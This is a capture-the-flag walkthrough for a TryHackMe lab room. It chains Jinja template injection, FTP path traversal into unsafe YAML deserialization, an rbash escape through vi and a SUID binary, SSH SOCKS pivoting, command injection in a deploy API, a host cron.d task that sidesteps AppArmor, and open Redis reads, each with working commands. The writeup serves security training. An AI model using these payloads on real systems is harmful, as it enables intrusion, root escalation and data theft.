# Side Quest 6 - The Matryoshka

Created By: Shankar Adhikary (hacker_anna)

Guide for the room [SQ6: The Matryoshka](https://tryhackme.com/room/sq6-the-matryoshka-h34s). The chain goes through a vulnerable portal, a telemetry pipeline, a restricted shell, a second container network, and a host task. Use a Kali machine connected to the VPN. The AttackBox is not required. The ports below were observed in the analyzed instance; confirm them on your machine.

```bash
export TARGET='IP_DA_LAB_MACHINE'
```

## 1. Find the first wall

The room exposes many fake services. The **Cypher Relay — Operator Portal** portal responded on port `5723`. Test the `node` parameter of `/status` with `{{7*7}}`: the return value `49` demonstrates that the input is interpreted by Jinja. From the template injection, read `/app/flag.txt` in the portal container and check the first flag.

```bash
curl -G --data-urlencode 'node={{7*7}}' "http://${TARGET}:5723/status"
curl -G \
  --data-urlencode "node={{cycler.__init__.__globals__.os.popen('cat /app/flag.txt').read()}}" \
  "http://${TARGET}:5723/status"
```

The same access lets you read `/etc/relay/pipeline.conf`. It points to the anonymous FTP `dropbox:21`, the `collector`, which normalizes records into `/ingest/normalized`, and the `builder`, which compiles manifests in `normalized/manifests`.

Answer: `[REDACTED]`

## 2. Feed the pipeline

On the analyzed instance, FTP was published on port `7319`. The file `sample-telemetry.log` shows the format `timestamp|source|message`. The collector processes files ending in `.log` and creates receipts in `/processed`.

The `source` field controls the destination of the normalized record. Inspect the effective path before building the manifest: a traversal such as `../../incoming/<marker>` can write a file visible at the FTP root. From there, adjust `source` to place the content at `/ingest/normalized/manifests/<name>.yml`. **Use `.yml`**: the observed `builder` looks for that extension and ignores `.yaml`, `.json`, and `.manifest`.

The builder loads YAML with `yaml.load(..., Loader=yaml.Loader)`. A `!!python/object/apply:os.system` tag in a valid manifest allows running a command in the `builder` container. Before looking for the flag, do a harmless proof, for example, writing the output of `id` to a test file. Send the record to FTP as `.part` and rename it to `.log` after the transfer completes, avoiding partial reads.

```python
from ftplib import FTP
from io import BytesIO

ftp = FTP()
ftp.connect(TARGET, 7319)
ftp.login('anonymous', 'anonymous')
ftp.storbinary('STOR prova.part', BytesIO(registro.encode()))
ftp.rename('prova.part', 'prova.log')
ftp.quit()
```

The receipt will appear at `processed/prova.log.receipt`. After confirming the execution, look for the second flag at `/opt/build/flag.txt`. To bring the result to Kali, the command executed in the `builder` can send it to the internal FTP `dropbox:21`, which is also readable through the external port. In `/app/deploy/relay.env`, there is the configuration needed for the next access.

Answer: `[REDACTED]`

## 3. Escape the restricted shell

The SSH of the `gate` container was published on port `4117`. Use the user and password found in `relay.env`. The login opens `/usr/local/bin/relay-shell`, which reduces the `PATH` and starts `/bin/rbash`.

The `vi` editor is among the allowed commands. Inside it, set `/bin/sh` as the shell and call the SUID program `relay-token`:

```text
:set shell=/bin/sh
:! /usr/local/bin/relay-token
```

The binary reads `/opt/gate/flag.txt` and reveals the third flag. Examine its behavior before attempting to use it for other steps: it serves to deliver this flag, not to escape to the host.

Answer: `[REDACTED]`

## 4. Reach the administrative network

`gate` has a second interface on the `172.20.0.0/16` network, which is not directly reachable from the portal. SSH allows forwarding; open a SOCKS proxy on Kali:

```bash
ssh -N -D 127.0.0.1:10808 -p 4117 relay@"$TARGET"
```

On this network, `orchestrator` was found at `172.20.0.2:8000`. The deployment service accepts a shell step in the body of `POST /deploy`. Confirm the context and examine the `/host` mount:

```bash
curl --socks5-hostname 127.0.0.1:10808 \
  --data-raw 'id; ls -la /host' \
  http://172.20.0.2:8000/deploy
```

The fourth flag is at `/host/root/host_root.flag`.

Answer: `[REDACTED]`

## 5. The last wall

The deployment process has UID 0 and mounts the host disk at `/host`, but the AppArmor profile `relay-deploy (enforce)` blocks reading `/host/opt/relay/vault`. Confirm the profile at `/proc/self/attr/current`.

Since the host mount is writable, a temporary task in `/host/etc/cron.d` can run a script **through the host's cron**, outside that profile. Before reading the vault, make the script record `id` and `/proc/self/attr/current`; the expected result is `uid=0(root)` and `unconfined`. Then read `/opt/relay/vault/flag.txt` into a result file accessible through `/host`. Remove the task, the script, and the result after obtaining the fifth flag.

Answer: `[REDACTED]`

## 6. Isolated service

The sixth flag is independent of this chain. Among the ports that imitate Redis, `2341` stood out by the keys `cypher:note` and `cypher:side_flag`:

```bash
redis-cli -h "$TARGET" -p 2341 KEYS '*'
redis-cli -h "$TARGET" -p 2341 GET cypher:side_flag
```

Answer: `[REDACTED]`

## Check

The six questions follow, in this order, the steps: portal, builder, restricted shell, host, vault, and Redis. Record the flags obtained from each file and service in the room. This guide omits the complete answers to preserve the exercise.

## Helper files

The shell commands and the Python FTP submission snippet are in the guide itself. This mission does not use helper files published in the `scripts/` folder.

[Back to the 2026 Side Quests](README.md)
